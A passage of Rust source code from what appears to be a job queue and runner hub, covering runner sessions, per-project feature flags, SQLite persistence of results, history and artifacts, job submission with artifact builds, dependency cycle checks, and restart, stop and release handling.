    }

    /// Whether this machine has podman (exec's hooks, at open): without it, an image artifact is never built here.
    pub fn set_local_podman(&self, on: bool) {
        self.lock().local_podman = on;
    }

    /// This machine's opt-in features, as `runtime.db` keeps them (`kv` rows `local-feature/<project>`, a JSON array
    /// of feature names), loaded once at the start. A row that does not parse is dropped.
    pub fn load_local_features(&self, rows: Vec<(String, String)>) {
        let mut set = BTreeSet::new();
        for (key, value) in rows {
            let Some(project) = key.strip_prefix(LOCAL_FEATURE_KV) else {
                continue;
            };
            let Ok(names) = serde_json::from_str::<Vec<String>>(&value) else {
                continue;
            };
            for f in names.iter().filter_map(|n| Feature::parse(n)) {
                set.insert((f, ProjectId(project.to_string())));
            }
        }
        self.lock().local_enabled = set;
    }

    /// FEATURE switched ON or off on this machine for PROJECT's jobs, kept in `runtime.db`; the set after.
    pub fn set_local_feature(
        &self,
        project: &ProjectId,
        feature: Feature,
        on: bool,
    ) -> BTreeSet<(Feature, ProjectId)> {
        let (set, names) = {
            let mut st = self.lock();
            let entry = (feature, project.clone());
            if on {
                st.local_enabled.insert(entry);
            } else {
                st.local_enabled.remove(&entry);
            }
            let names: Vec<&str> = st
                .local_enabled
                .iter()
                .filter(|(_, p)| p == project)
                .map(|(f, _)| f.name())
                .collect();
            (
                st.local_enabled.clone(),
                serde_json::json!(names).to_string(),
            )
        };
        let key = format!("{LOCAL_FEATURE_KV}{}", project.as_str());
        self.persist(Box::new(move |c| {
            c.execute(
                "insert into kv(key, value) values (?1, ?2) on conflict(key) do update set value = excluded.value",
                [&key, &names],
            )
            .map(|_| ())?;
            Ok(())
        }));
        set
    }

    /// This machine's opt-in features, per project.
    pub fn local_features(&self) -> BTreeSet<(Feature, ProjectId)> {
        self.lock().local_enabled.clone()
    }

    /// Whether this machine has FEATURE switched on for PROJECT's jobs.
    pub fn local_feature(&self, project: &ProjectId, feature: Feature) -> bool {
        self.lock()
            .local_enabled
            .contains(&(feature, project.clone()))
    }

    /// Job ID's spec as the queue holds it (an artifact job's, which no start request carries).
    pub fn spec(&self, id: &str) -> Option<JobSpec> {
        self.lock().job(id).map(|j| j.spec)
    }

    /// Runner NAME's opt-in features per project, as the registry's record has them.
    pub fn set_enabled(&self, name: &str, enabled: BTreeSet<(Feature, ProjectId)>) {
        if let Some(r) = self.lock().runners.get_mut(name) {
            r.enabled = enabled;
        }
    }

    /// Runner CFG linked over T: its sessions opened, `serve` started on them, the link the queue's (REMOTE is the
    /// runner a first link adds). A dial refused for a login the user must do, or for a changed host key, puts a
    /// runner the queue knows in `needs login` with the command its card shows, until its next `hello`; nothing is
    /// placed there meanwhile. Any other failure (a lost link) leaves its state as the loss made it.
    pub async fn dial(
        self: &Arc<Self>,
        t: &dyn super::transport::Transport,
        cfg: &super::RunnerCfg,
        remote: RemoteRunner,
    ) -> Result<(), super::transport::LinkError> {
        use super::transport::{LinkError, Login};
        let channels = match t.open(cfg).await {
            Ok(c) => c,
            Err(e) => {
                let login = match &e {
                    LinkError::HostKeyChanged => Some(Login::HostKeyChanged),
                    LinkError::NeedsLogin(l) => Some(l.clone()),
                    _ => None,
                };
                if let Some(l) = login
                    && let Some(r) = self.lock().runners.get_mut(&cfg.name)
                {
                    r.state = RunnerState::NeedsLogin(l.command(&cfg.host));
                }
                return Err(e);
            }
        };
        let session = Session::start(&cfg.name, channels, self.route(), self.link_events());
        if !self.set_session(&cfg.name, session.clone()) {
            self.add_runner(remote, session);
        }
        Ok(())
    }

    /// The user's `runners/unbench`: NAME back in rotation, with no strikes.
    pub fn unbench(&self, name: &str) {
        if let Some(r) = self.lock().runners.get_mut(name) {
            r.strikes.clear();
            if matches!(r.state, RunnerState::Benched(_)) {
                r.state = RunnerState::Ready;
            }
        }
    }

    /// Runner NAME's session now (to end it before a new link is made).
    pub fn session(&self, name: &str) -> Option<Session> {
        self.lock().runners.get(name).map(|r| r.session.clone())
    }

    /// Runner NAME on a new SESSION (a reconnect, or a changed profile): it says `hello` now and is ready at its
    /// `hello-ok`; its strikes stay. False when no runner of that name is known.
    pub fn set_session(&self, name: &str, session: Session) -> bool {
        let mut st = self.lock();
        let Some(r) = st.runners.get_mut(name) else {
            return false;
        };
        session.send(Frame::Hello {
            version: PROTO_VERSION,
            hub_id: self.hub_id.clone(),
        });
        r.session = session;
        r.state = RunnerState::Unreachable { since: 0 };
        true
    }

    /// Runner NAME's trust and accept as its registry record now says.
    pub fn set_runner(&self, name: &str, trust: RunnerTrust, accept: Accept) -> bool {
        match self.lock().runners.get_mut(name) {
            Some(r) => {
                r.r.trust = trust;
                r.r.accept = accept;
                true
            }
            None => false,
        }
    }

    /// How many jobs are offered to, or running on, runner NAME.
    pub fn runner_jobs(&self, name: &str) -> u32 {
        self.lock().on_runner(name) as u32
    }

    /// The memory runner NAME had available at its last ready, MiB: what the runner list counts its room for jobs from.
    pub fn available_mib(&self, name: &str) -> Option<u64> {
        let st = self.lock();
        Some(st.runners.get(name)?.ready.as_ref()?.available_mib)
    }

    /// Runner NAME forgotten (its session ends). Refused, with the reason, while a job is on it.
    pub fn remove_runner(&self, name: &str) -> villa::Result<()> {
        let mut st = self.lock();
        let busy = st.on_runner(name);
        if busy > 0 {
            return Err(villa::Error::invalid(format!(
                "{busy} job(s) are on {name}: stop them or wait for them to end"
            )));
        }
        st.runners.remove(name);
        Ok(())
    }

    /// Drops job ID's rows (`rq_rows`): it ended, and its result holds them.
    fn drop_rows(&self, st: &mut St, id: &str) {
        st.rows.remove(id);
        let id = id.to_string();
        self.persist(Box::new(move |c| {
            c.execute("delete from rq_rows where job = ?1", [&id])?;
            Ok(())
        }));
    }

    /// Writes JOB's attempts through to the job store as the attempt protocol has them now (a restart reads them back).
    fn put_attempts(st: &mut St, job: &str) {
        let rows = st.attempts.of(job);
        if let Err(e) = st.store.put_attempts(job, &rows) {
            tracing::warn!("runners: job {job}: its attempts not kept: {}", e.message());
        }
    }

    /// Attempt R on RUNNER gave ROW the result VERDICT: kept with its job's rows, and in `rq_rows`.
    fn record_row(&self, st: &mut St, r: &JobRef, row: &str, verdict: &str, runner: &str) {
        st.rows
            .entry(r.job.clone())
            .or_default()
            .record(r.attempt, row, verdict, runner);
        let (job, attempt, row, verdict, machine) = (
            r.job.clone(),
            r.attempt,
            row.to_string(),
            verdict.to_string(),
            runner.to_string(),
        );
        self.persist(Box::new(move |c| {
            c.execute(
                "insert or replace into rq_rows(job, attempt, row, verdict, machine) values (?1, ?2, ?3, ?4, ?5)",
                (job, attempt, row, verdict, machine),
            )?;
            Ok(())
        }));
    }

    /// The rows the hub's copy of attempt N's log at PATH shows, read with PARSER up to its last whole line, recorded
    /// as that attempt's: a runner sends its `row` frames at an attempt's end, and a lost attempt sends none.
    fn rows_from_log(&self, st: &mut St, job: &str, n: u32, parser: &str, path: &std::path::Path) {
        use sleipnir::linux::parse;
        let Some(a) = st.attempts.attempt(job, n) else {
            return;
        };
        let (r, runner) = (
            JobRef {
                job: job.into(),
                attempt: n,
                nonce: a.nonce,
            },
            a.runner.clone(),
        );
        let Ok(parser) = parse::Parser::from_name(parser) else {
            return;
        };
        let mut log = std::fs::read(path).unwrap_or_default();
        log.truncate(log.iter().rposition(|&b| b == b'\n').map_or(0, |i| i + 1));
        for row in parse::parse(&parser, &log).rows {
            let verdict = serde_json::to_value(parse::RowVerdict::of(&row))
                .ok()
                .and_then(|v| v.as_str().map(String::from))
                .unwrap_or_default();
            self.record_row(st, &r, &row.name, &verdict, &runner);
        }
    }

    /// RESULT, a runner's verdict for a job of SPEC on MACHINE at NOW, as the history placement learns from
    /// (`rq_history`).
    fn record_run(&self, st: &mut St, spec: &JobSpec, machine: &str, result: &Value, now: u64) {
        let Some(row) = hist_row(spec, machine, result, now) else {
            return;
        };
        let verdict = serde_json::to_string(&row.verdict).unwrap_or_default();
        let (key, machine, warm, wall, cpu, peak, at, io_mib) = (
            row.key.clone(),
            row.machine.clone(),
            row.warm,
            row.wall_s,
            row.cpu_s,
            row.mem_peak_mib as i64,
            row.at as f64,
            row.io_mib as i64,
        );
        self.persist(Box::new(move |c| {
            c.execute(
                "insert into rq_history(key, machine, warm, wall, cpu, peak_mib, verdict, at, io_mib) \
                 values (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9)",
                (key, machine, warm, wall, cpu, peak, verdict, at, io_mib),
            )?;
            Ok(())
        }));
        st.learn(row);
    }

    /// The rows and the history the database kept (a hub restart): each job's rows come back, and placement learns
    /// again from the runs, in the order it first did.
    pub fn restore_kept(&self, k: Kept) {
        let mut st = self.lock();
        for r in k.rows {
            st.rows
                .entry(r.job)
                .or_default()
                .record(r.attempt, &r.row, &r.verdict, &r.machine);
        }
        for h in k.history {
            st.learn(h);
        }
        for (sid, machine) in k.prefs {
            st.prefs.insert(sid, Machine::parse(Some(&machine)));
        }
        // a build whose job did not come back with the hub is cleared; one whose job did keeps its row
        let live: Vec<JobId> = st.store.live().into_iter().map(|j| JobId(j.id)).collect();
        st.artifacts = ArtifactIndex::load(k.artifacts);
        st.artifacts.restore(&live);
        self.flush_artifacts(&mut st);
        st.records = super::records::Records::load(k.records);
        let now = crate::clock::wall_secs() as u64;
        st.records.prune(now);
        self.flush_records(&mut st);
        for l in k.unit_lists {
            st.unit_lists
                .insert((l.project, l.role, l.stage), (l.tree_key, l.units));
        }
        // the graph of the last run's end is the baseline: what the hub starts with is then a change from it
        st.graph = super::graph::at(&k.graph, u64::MAX);
        st.graph_events = k.graph;
    }

    /// The unit list stage STAGE of PROJECT's ROLE listed on its last run, when that run was of the tree TREE_KEY: the
    /// units with their dependencies. None: it never listed (or the tree changed since), so no key can be made.
    pub fn unit_list(
        &self,
        project: &str,
        role: forseti::Role,
        stage: &str,
        tree_key: &str,
    ) -> Option<Vec<forseti::passkey::UnitDef>> {
        let st = self.lock();
        let (tree, text) = st.unit_lists.get(&(
            project.to_string(),
            role.name().to_string(),
            stage.to_string(),
        ))?;
        if tree != tree_key {
            return None;
        }
        super::unitcache::read_units("lines", text).ok()
    }

    /// Keeps the unit list a run of STAGE listed at TREE_KEY (and writes it to `runtime.db`).
    fn keep_unit_list(
        &self,
        st: &mut St,
        project: &str,
        role: forseti::Role,
        stage: &str,
        tree_key: &str,
        units: &[forseti::passkey::UnitDef],
    ) {
        let text: String = units
            .iter()
            .map(|u| format!("{} {} {}\n", u.name, u.dir, u.deps.join(" ")))
            .collect();
        let key = (
            project.to_string(),
            role.name().to_string(),
            stage.to_string(),
        );
        if st.unit_lists.get(&key) == Some(&(tree_key.to_string(), text.clone())) {
            return;
        }
        st.unit_lists
            .insert(key.clone(), (tree_key.to_string(), text.clone()));
        let (p, r, s, t) = (key.0, key.1, key.2, tree_key.to_string());
        self.persist(Box::new(move |c| {
            c.execute(
                "insert or replace into pass_units(project, role, stage, tree_key, units) \
                 values (?1, ?2, ?3, ?4, ?5)",
                (p, r, s, t, text),
            )?;
            Ok(())
        }));
    }

    /// Writes what the pass records changed to `runtime.db`.
    fn flush_records(&self, st: &mut St) {
        use super::records::Change;
        for change in st.records.take_changes() {
            self.persist(Box::new(move |c| {
                match change {
                    Change::Put(r) => {
                        c.execute(
                            "insert or replace into pass_records(stage, key, unit, project, role, machine, \
                             \"commit\", dirty, tag, tests, at, last_hit) \
                             values (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, ?11, ?12)",
                            (
                                r.stage,
                                r.key,
                                r.unit,
                                r.project,
                                r.role.name(),
                                r.machine,
                                r.commit,
                                i64::from(r.dirty),
                                r.tag,
                                i64::from(r.tests),
                                r.at as i64,
                                r.last_hit as i64,
                            ),
                        )?;
                    }
                    Change::Hit {
                        stage,
                        key,
                        unit,
                        project,
                        role,
                        at,
                    } => {
                        c.execute(
                            "update pass_records set last_hit = ?1 where stage = ?2 and key = ?3 and unit = ?4 \
                             and project = ?5 and role = ?6",
                            (at as i64, stage, key, unit, project, role.name()),
                        )?;
                    }
                    Change::Drop {
                        stage,
                        key,
                        unit,
                        project,
                        role,
                    } => {
                        c.execute(
                            "delete from pass_records where stage = ?1 and key = ?2 and unit = ?3 \
                             and project = ?4 and role = ?5",
                            (stage, key, unit, project, role.name()),
                        )?;
                    }
                }
                Ok(())
            }));
        }
    }

    /// The machines that are the user's own: this one, and the runners of trust `mine`.
    fn mine_names(st: &St) -> Vec<String> {
        st.runners
            .iter()
            .filter(|(_, r)| r.r.trust == RunnerTrust::Mine)
            .map(|(n, _)| n.clone())
            .collect()
    }

    /// Keeps a pass record (the caller wrote it after a pass on a `mine` runner); false when refused.
    pub fn record_pass(&self, rec: super::records::Record) -> bool {
        let mut st = self.lock();
        let mine = Self::mine_names(&st);
        let m = |name: &str| name == LOCAL || mine.iter().any(|n| n == name);
        let ok = st.records.put(rec, &m);
        self.flush_records(&mut st);
        ok
    }

    /// The `at` of the usable record of WANT; counts a hit unless PEEK.
    pub fn pass_record(&self, want: &super::records::Want, now: u64, peek: bool) -> Option<u64> {
        let mut st = self.lock();
        let mine = Self::mine_names(&st);
        let m = |name: &str| name == LOCAL || mine.iter().any(|n| n == name);
        let got = if peek {
            st.records.peek(want, &m)
        } else {
            st.records.lookup(want, now, &m)
        };
        self.flush_records(&mut st);
        got
    }

    /// `jobs records prune`: drops the records unused for 14 days; how many went.
    pub fn prune_records(&self, now: u64) -> usize {
        let mut st = self.lock();
        let n = st.records.prune(now);
        self.flush_records(&mut st);
        n
    }

    /// Count what each job here uses from now on, as READ says (design §0.3 R2, C1): the hub gives its jobs' slices.
    pub fn read_local_use(&self, read: LocalUse) {
        *saman::lock(&self.local_use) = Some(read);
    }

    /// Each running job here counts what its slice uses now: a job whose slice can't be read counts its whole
    /// reservation, and the queue says so once for it.
    fn count_local_use(&self, st: &mut St) {
        let read = saman::lock(&self.local_use);
        let Some(read) = read.as_ref() else { return };
        let St {
            local_running,
            unread,
            unread_said,
            ..
        } = st;
        for (id, rj) in local_running.iter_mut() {
            rj.current_mib = match read(id) {
                Some(mib) => mib,
                None => {
                    if unread.insert(id.clone()) {
                        *unread_said += 1;
                        tracing::warn!(
                            "runners: job {id}'s slice can't be read; it counts its whole reservation"
                        );
                    }
                    rj.reserve_mib
                }
            };
        }
        unread.retain(|id| local_running.contains_key(id));
    }

    /// Whether a job of SPEC (its name the job's id) may need what it names: each a job the queue holds or saw end,
    /// and none that waits on it (a cycle, named in order from the new job). The error is in the user's words.
    pub fn check_needs(&self, spec: &JobSpec) -> villa::Result<()> {
        if spec.needs.is_empty() {
            return Ok(());
        }
        let st = self.lock();
        if let Some(n) = spec.needs.iter().find(|n| st.store.get(&n.0).is_none()) {
            return Err(villa::Error::invalid(format!(
                "it needs job {n}, which the queue doesn't know"
            )));
        }
        let mut jobs: Vec<Job> = st.store.live().iter().map(Self::forseti_job).collect();
        // the new job too, so a cycle through it shows
        let new = Submit {
            id: spec.name.clone(),
            session: None,
            own: Priority::P3,
            spec: spec.clone(),
            place: Placement::default(),
            pending: Value::Null,
            inputs: None,
        };
        jobs.push(Self::forseti_job(&new_job(&new, 0)));
        forseti::check_no_cycle(&jobs, spec).map_err(|mut cycle| {
            if let Some(i) = cycle.iter().position(|j| j.0 == spec.name) {
                cycle.rotate_left(i);
            }
            if let Some(first) = cycle.first().cloned() {
                cycle.push(first);
            }
            let names: Vec<String> = cycle.iter().map(|j| j.0.clone()).collect();
            villa::Error::invalid(format!("its needs make a cycle: {}", names.join(" → ")))
        })
    }

    /// A job enters the queue at NOW, and the queue's tick is woken. With frozen inputs, its trust is theirs (design
    /// §6.6: from what the public origin has, and the keys it names), whatever the spec said, and they are kept in
    /// `rq_input`.
    pub fn submit(&self, s: Submit, now: u64) {
        self.enter(s, now);
        self.wake_tick();
    }

    /// [`submit`](Self::submit) without waking the tick: a caller that ticks at once itself (`exec`'s start, so a job
    /// admitted at once is its own to launch, never the background tick's) wakes it after that tick.
    pub fn enter(&self, mut s: Submit, now: u64) {
        // the session's preference, the user's move: its job goes there when it names no machine and may go there
        if s.place.machine == Machine::Auto
            && let Some(to) = s
                .session
                .as_ref()
                .and_then(|sid| self.lock().prefs.get(sid).cloned())
        {
            let probe = new_job(&s, now);
            if Self::refusal_on(&self.lock(), &probe, &to).is_none() {
                s.place.machine = to;
                s.place.by_user = true;
            }
        }
        if let Some(f) = &s.inputs {
            s.spec.trust = f.trust(&s.place.keys);
            // the tree's size class keys the job's history (design §5.3 item 5)
            s.spec.derived.tree_bucket = Some(forseti::tree_bucket(f.tree_bytes));
        }
        // each artifact the job uses: present, building (the job needs that job) or to make (a job of its own, which the
        // job needs): looked up and claimed in one step under the queue's lock, so two consumers of one key make one job
        let mut builds: Vec<Submit> = vec![];
        let mut out = vec![];
        {
            let mut st = self.lock();
            for u in s.spec.artifacts.clone() {
                let mut want =
                    st.artifacts
                        .want(&u.key, &s.spec.project, s.spec.role, &u.kind, &u.use_, now);
                // a build row whose job the store holds no longer live (it left without an end) builds nothing: never
                // wait on it, build again
                if let artifacts::Want::Building { job } = &want
                    && st.job(&job.0).is_none()
                    && !st.entering.contains(&job.0)
                {
                    st.artifacts.failed(&u.key);
                    want = st.artifacts.want(
                        &u.key,
                        &s.spec.project,
                        s.spec.role,
                        &u.kind,
                        &u.use_,
                        now,
                    );
                }
                match want {
                    artifacts::Want::Present { .. } => {}
                    artifacts::Want::Building { job } => s.spec.needs.push(job),
                    artifacts::Want::Create { job } => {
                        s.spec.needs.push(job.clone());
                        match u.build {
                            Some(b) => {
                                let mut spec = *b;
                                spec.role = s.spec.role;
                                spec.name = job.0.clone();
                                // the build reads its consumer's tree (the Containerfile is in it)
                                if spec.tree.as_os_str().is_empty() {
                                    spec.tree.clone_from(&s.spec.tree);
                                }
                                if spec.project.as_str().is_empty() {
                                    spec.project.clone_from(&s.spec.project);
                                }
                                // the build's id is its key's and role's: the store starts it over, a failed build's
                                // end not this one's
                                st.entering.insert(job.0.clone());
                                builds.push(Submit {
                                    id: job.0.clone(),
                                    session: s.session.clone(),
                                    own: s.own,
                                    spec,
                                    // a build is no stage of a check: nothing joins it or reuses it by a stage's identity
                                    place: Placement {
                                        pack: None,
                                        ..s.place.clone()
                                    },
                                    pending: Value::Null,
                                    inputs: s.inputs.clone(),
                                });
                            }
                            // nothing says how to build it: its build ends at once, and the consumer as infra,
                            // naming the artifact
                            None => {
                                let text = format!(
                                    "nothing says how to build artifact {} {}",
                                    u.kind, u.key.0
                                );
                                let mut b = new_job(
                                    &Submit {
                                        id: job.0.clone(),
                                        session: s.session.clone(),
                                        own: s.own,
                                        spec: blank_spec(&job.0),
                                        place: Placement::default(),
                                        pending: Value::Null,
                                        inputs: None,
                                    },
                                    now,
                                );
                                b.kind = jb::Kind::Build;
                                b.builds = Some(u.key.0.clone());
                                let row = jb::ArtifactRow {
                                    key: u.key.0.clone(),
                                    kind: u.kind.clone(),
                                    size: 0,
                                    builder: job.0.clone(),
                                    evicted_on: BTreeSet::new(),
                                    pins: vec![],
                                    last_used: now,
                                };
                                if let Err(e) = st.store.put_artifact(&row) {
                                    tracing::warn!(
                                        "runners: artifact {}: {}",
                                        row.key,
                                        e.message()
                                    );
                                }
                                let end = End {
                                    verdict: forseti::Verdict::Infra(text.clone()),
                                    at: now,
                                    how: How::Cancelled(jb::Stop {
                                        by: format!("the hub: {text}"),
                                        at: now,
                                    }),
                                };
                                match st.store.submit_ended(b, end) {
                                    Ok(fx) => self.carry(&mut st, fx, None, now, &mut out),
                                    Err(e) => {
                                        tracing::warn!("runners: job {}: {}", job.0, e.message())
                                    }
                                }
                            }
                        }
                    }
                }
            }
            self.flush_artifacts(&mut st);
            st.outbox.extend(out);
        }
        // the builds first: the store takes a job only once every job it needs is in it
        for b in builds {
            self.enter(b, now);
        }
        let mut st = self.lock();
        if let Some(p) = &s.place.pack {
            st.checks
                .enter(&s.id, &p.identity, p.role, s.session.clone(), now);
        }
        let j = new_job(&s, now);
        if let Some(key) = j.builds.clone() {
            let row = jb::ArtifactRow {
                key,
                kind: s
                    .spec
                    .derived
                    .build
                    .as_ref()
                    .map(|b| b.kind.clone())
                    .unwrap_or_default(),
                size: 0,
                builder: j.id.clone(),
                evicted_on: BTreeSet::new(),
                pins: vec![],
                last_used: now,
            };
            if let Err(e) = st.store.put_artifact(&row) {
                tracing::warn!("runners: artifact {}: {}", row.key, e.message());
            }
        }
        let fx = st.store.enter(j, s.inputs.as_ref(), &St::ctx(now));
        st.entering.remove(&s.id);
        let mut out = vec![];
        match fx {
            Ok(fx) => self.carry(&mut st, fx, None, now, &mut out),
            Err(e) => tracing::warn!("runners: job {}: {}", s.id, e.message()),
        }
        st.outbox.extend(out);
    }

    /// Writes what the artifact index changed to `runtime.db`.
    fn flush_artifacts(&self, st: &mut St) {
        for change in st.artifacts.take_changes() {
            self.persist(Box::new(move |c| {
                match change {
                    artifacts::Change::Put(r) => {
                        let pins: Vec<&str> = r.pins.iter().map(String::as_str).collect();
                        c.execute(
                            "insert or replace into artifacts(key, role, project, kind, use_, route, runner, job, \
                             state, size, made, last_used, pins) values (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, \
                             ?11, ?12, ?13)",
                            (
                                r.key.0,
                                r.role.name(),
                                r.project.0,
                                r.kind,
                                r.use_,
                                r.route,
                                r.runner,
                                r.job.map(|j| j.0),
                                r.state.name(),
                                r.size as i64,
                                r.made as i64,
                                r.last_used as i64,
                                pins.join("\n"),
                            ),
                        )?;
                    }
                    artifacts::Change::Delete(key, role) => {
                        c.execute(
                            "delete from artifacts where key = ?1 and role = ?2",
                            (key.0, role.name()),
                        )?;
                    }
                }
                Ok(())
            }));
        }
    }

    /// Wakes the queue's tick: a job may wait.
    pub fn wake_tick(&self) {
        self.wake.notify_one();
    }

    /// Carries out what the store's transitions caused (FX): an end goes to the artifact index and the checks, the
    /// maps of its attempts go, and the job layer hears it (OUT), unless its caller tells it itself (TOLD) or it ran
    /// here (the job layer's own); a cancel goes to the attempt's runner; a forgotten attempt leaves every map keyed
    /// by it. A unit here is stopped by the job layer, which asked for the stop.
    fn carry(
        &self,
        st: &mut St,
        fx: Vec<(String, jb::Effect)>,
        told: Option<&str>,
        now: u64,
        out: &mut Vec<Outcome>,
    ) {
        for (id, e) in fx {
            match e {
                jb::Effect::Ended(v) => {
                    st.on_end(&id, &v);
                    st.attempts.forget(&id);
                    Self::put_attempts(st, &id);
                    st.unit_runs.remove(&id);
                    st.on.remove(&id);
                    self.drop_rows(st, &id);
                    if told == Some(id.as_str()) || st.local_running.contains_key(&id) {
                        continue;
                    }
                    let Some(j) = st.store.get(&id) else { continue };
                    let result = j
                        .phase
                        .ended()
                        .map_or_else(|| json!({"verdict": v}), |e| Self::end_result(st, e));
                    out.push(Outcome::Done {
                        id,
                        attempt: j.attempt,
                        result,
                        shared: None,
                        machine: None,
                        back: None,
                    });
                }
                jb::Effect::Cancel { .. } => {
                    let effects = st.attempts.step(now, AEvent::Cancel { job: id.clone() });
                    self.apply(st, effects, now, out);
                    Self::put_attempts(st, &id);
                }
                jb::Effect::Kill => {}
                jb::Effect::Forget { attempt } => self.forget(st, &id, attempt),
            }
        }
    }

    /// Attempt ATTEMPT of job ID left its job (requeued, or the job ended): what the queue kept for it goes. The
    /// attempt protocol keeps a requeued attempt, whose late result is kept as that attempt's.
    fn forget(&self, st: &mut St, id: &str, attempt: u32) {
        let key = (id.to_string(), attempt);
        st.syncs.remove(&key);
        st.keyed.remove(&key);
        st.on.remove(id);
        self.redactors().remove(&key);
    }

    /// The result the job layer is told of END, an end the store gave (a runner's verdict is told with its own
    /// result): its verdict, and for a consumer of an artifact whose build failed, that artifact named.
    fn end_result(st: &St, end: &End) -> Value {
        if let How::Need { job, .. } = &end.how
            && let Some(key) = st.store.get(job).and_then(|b| b.builds)
        {
            let kind = st
                .store
                .artifact_row(&key)
                .map(|r| r.kind)
                .unwrap_or_default();
            let text = artifacts::failure_text(
                &kind,
                &forseti::artifact::ArtifactKey(key),
                &JobId(job.clone()),
            );
            return json!({ "verdict": forseti::Verdict::Infra(text) });
        }
        json!({ "verdict": end.verdict })
    }

    /// The hub started again at NOW (its restart story, read from the store): the attempt protocol gets back the
    /// attempts the store kept, every one still open detached until its runner's `hello`; every live job takes the
    /// store's restart (ALIVE says which jobs here still run, adopted by their units: the rest end). What ended goes to
    /// the job layer. A second call changes nothing.
    pub fn restart(&self, alive: &dyn Fn(&str) -> bool, now: u64) -> Vec<Outcome> {
        let mut st = self.lock();
        let mut out = vec![];
        if st.attempts.attempts().next().is_none() {
            for (job, n, a) in st.store.attempt_rows() {
                let Some(j) = st.job(&job) else { continue };
                let current = j.attempt == n;
                // a requeued attempt whose rows the next one reruns still stops when its runner lists it
                if a.state == attempts::AttemptState::Requeued
                    && selects_rows(&j.spec, j.place.suite.as_ref())
                {
                    st.cancel_late.insert((job.clone(), n));
                }
                let stopping = matches!(j.phase, Phase::Stopping { .. });
                st.attempts
                    .restore(&job, n, a, current, j.spec.restartable, stopping);
            }
            let effects = st.attempts.step(now, AEvent::HubRestarted);
            self.apply(&mut st, effects, now, &mut out);
        }
        match st.store.restart(alive, &St::ctx(now)) {
            Ok(fx) => self.carry(&mut st, fx, None, now, &mut out),
            Err(e) => tracing::warn!("runners: the job store's restart: {}", e.message()),
        }
        let jobs: BTreeSet<String> = st
            .attempts
            .attempts()
            .map(|((j, _), _)| j.clone())
            .collect();
        for j in jobs {
            Self::put_attempts(&mut st, &j);
        }
        drop(st);
        self.wake.notify_one();
        out
    }

    /// A job that runs here since before a hub restart (its unit adopted): it counts against this machine's room until
    /// it ends. One the store doesn't hold as running here (it never knew it) enters as running here.
    pub fn adopt(&self, id: &str, own: Priority, now: u64) {
        let mut st = self.lock();
        st.local_running
            .insert(id.to_string(), running(id, own, now, 512, 1));
        if st.job(id).is_some_and(|j| j.phase.here()) {
            return;
        }
        let s = Submit {
            id: id.into(),
            session: None,
            own,
            spec: blank_spec(id),
            place: Placement::default(),
            pending: Value::Null,
            inputs: None,
        };
        let ctx = St::ctx(now);
        let entered = st.store.submit(new_job(&s, now), &ctx).and_then(|_| {
            st.store.apply(
                id,
                jb::Event::Placed {
                    site: Site::Local,
                    attempt: 1,
                },
                &ctx,
            )
        });
        if let Err(e) = entered {
            tracing::warn!("runners: job {id}: not adopted: {}", e.message());
        }
    }

    /// Job ID ran here to RESULT at NOW (`{"verdict", "wall_s"}`): a pass or a red is this machine's history, as a
    /// runner's is (call it before [`Queue::release`]).
    pub fn ran_here(&self, id: &str, result: &Value, now: u64) {
        let mut st = self.lock();
        let Some(spec) = st.job(id).filter(|j| j.phase.here()).map(|j| j.spec) else {
            return;
        };
        if let Some(v) = verdict_of(result) {
            let fx = st.apply(id, jb::Event::Verdict(v), now);
            let mut out = vec![];
            self.carry(&mut st, fx, Some(id), now, &mut out);
            st.outbox.extend(out);
        }
        self.record_run(&mut st, &spec, LOCAL, result, now);
    }

    /// Job ID ended here, or never started: it frees its room. One that left without a verdict ([`Queue::ran_here`]:
    /// stopped, timed out, never started) ends cancelled for the jobs that need it; one still queued is stopped.
    pub fn release(&self, id: &str) {
        let now = crate::clock::wall_secs() as u64;
        let mut st = self.lock();
        let ran_here = st.local_running.remove(id).is_some();
        let fx = match st.job(id).map(|j| j.phase) {
            Some(p) if p.here() => {
                st.apply(id, jb::Event::Verdict(forseti::Verdict::Cancelled), now)
            }
            Some(p) if p.queued() => st.apply(
                id,
                jb::Event::Stop(jb::Stop {
                    by: "the hub".into(),
                    at: now,
                }),
                now,
            ),
            _ => vec![],
        };
        let mut out = vec![];
        self.carry(&mut st, fx, Some(id), now, &mut out);
        st.outbox.extend(out);
        drop(st);
        if ran_here {
            self.local.release(id);
        }
    }

    /// The user's (BY's) stop of job ID at NOW, wherever it is: its phase after (ended cancelled when it was queued,
    /// stopping where an attempt runs: its runner is told, and a unit here is the job layer's to stop). A job the store
    /// doesn't hold, or that has ended, is refused, saying so. What ended goes to the job layer at the next tick.
    pub fn stop(&self, id: &str, by: &str, now: u64) -> villa::Result<Phase> {
        let mut st = self.lock();
        let j = st
            .store
            .get(id)
            .ok_or_else(|| villa::Error::not_found(format!("no job {id} in the queue")))?;
        if j.phase.ended().is_some() {
            return Err(villa::Error::invalid(format!(
                "job {id} has ended: {}",
                jb::render::phase(&j.phase)
            )));
        }
        let stop = jb::Stop {
            by: by.to_string(),
            at: now,
        };
        let fx = st.store.apply(id, jb::Event::Stop(stop), &St::ctx(now))?;
        let mut out = vec![];
        self.carry(&mut st, fx, Some(id), now, &mut out);
        st.outbox.extend(out);
        let phase = st
            .store
            .get(id)
            .map(|j| j.phase)
            .ok_or_else(|| villa::Error::not_found(format!("no job {id} in the queue")))?;
        drop(st);
        self.wake_tick();
        Ok(phase)
    }

    /// The cloud machine of RUNNER is gone (the sweeper ended it, or the cap did): its open attempts requeue at once,
    /// or end lost when they can't be restarted.
    pub fn cloud_gone(&self, runner: &str, now: u64) -> Vec<Outcome> {
        let mut st = self.lock();
        let effects = st.attempts.step(
            now,
            AEvent::CloudGone {
                runner: runner.into(),
            },
        );
        let mut out = vec![];
        self.apply(&mut st, effects, now, &mut out);
        out
    }

    /// Job ID is bumped to priority 1 (the user's `exec/bump`); false when the queue doesn't hold it.
    pub fn bump(&self, id: &str) -> bool {
        let mut st = self.lock();
        if st.job(id).is_none() {
            return false;
        }
        st.store.edit(id, |j| j.own = Priority::P1).is_ok()
    }

    /// What job ID starts from (its `Pending`).
    pub fn pending(&self, id: &str) -> Option<Value> {
        self.lock()
            .job(id)
            .map(|j| j.pending)
            .filter(|v| !v.is_null())
    }

    /// Job ID as the job store holds it, ended or not.
    pub fn job(&self, id: &str) -> Option<QJob> {
        self.lock().store.get(id)
    }

    /// Job ID's row as the job store has it, while it is live: where its attempt is (none while it waits), the
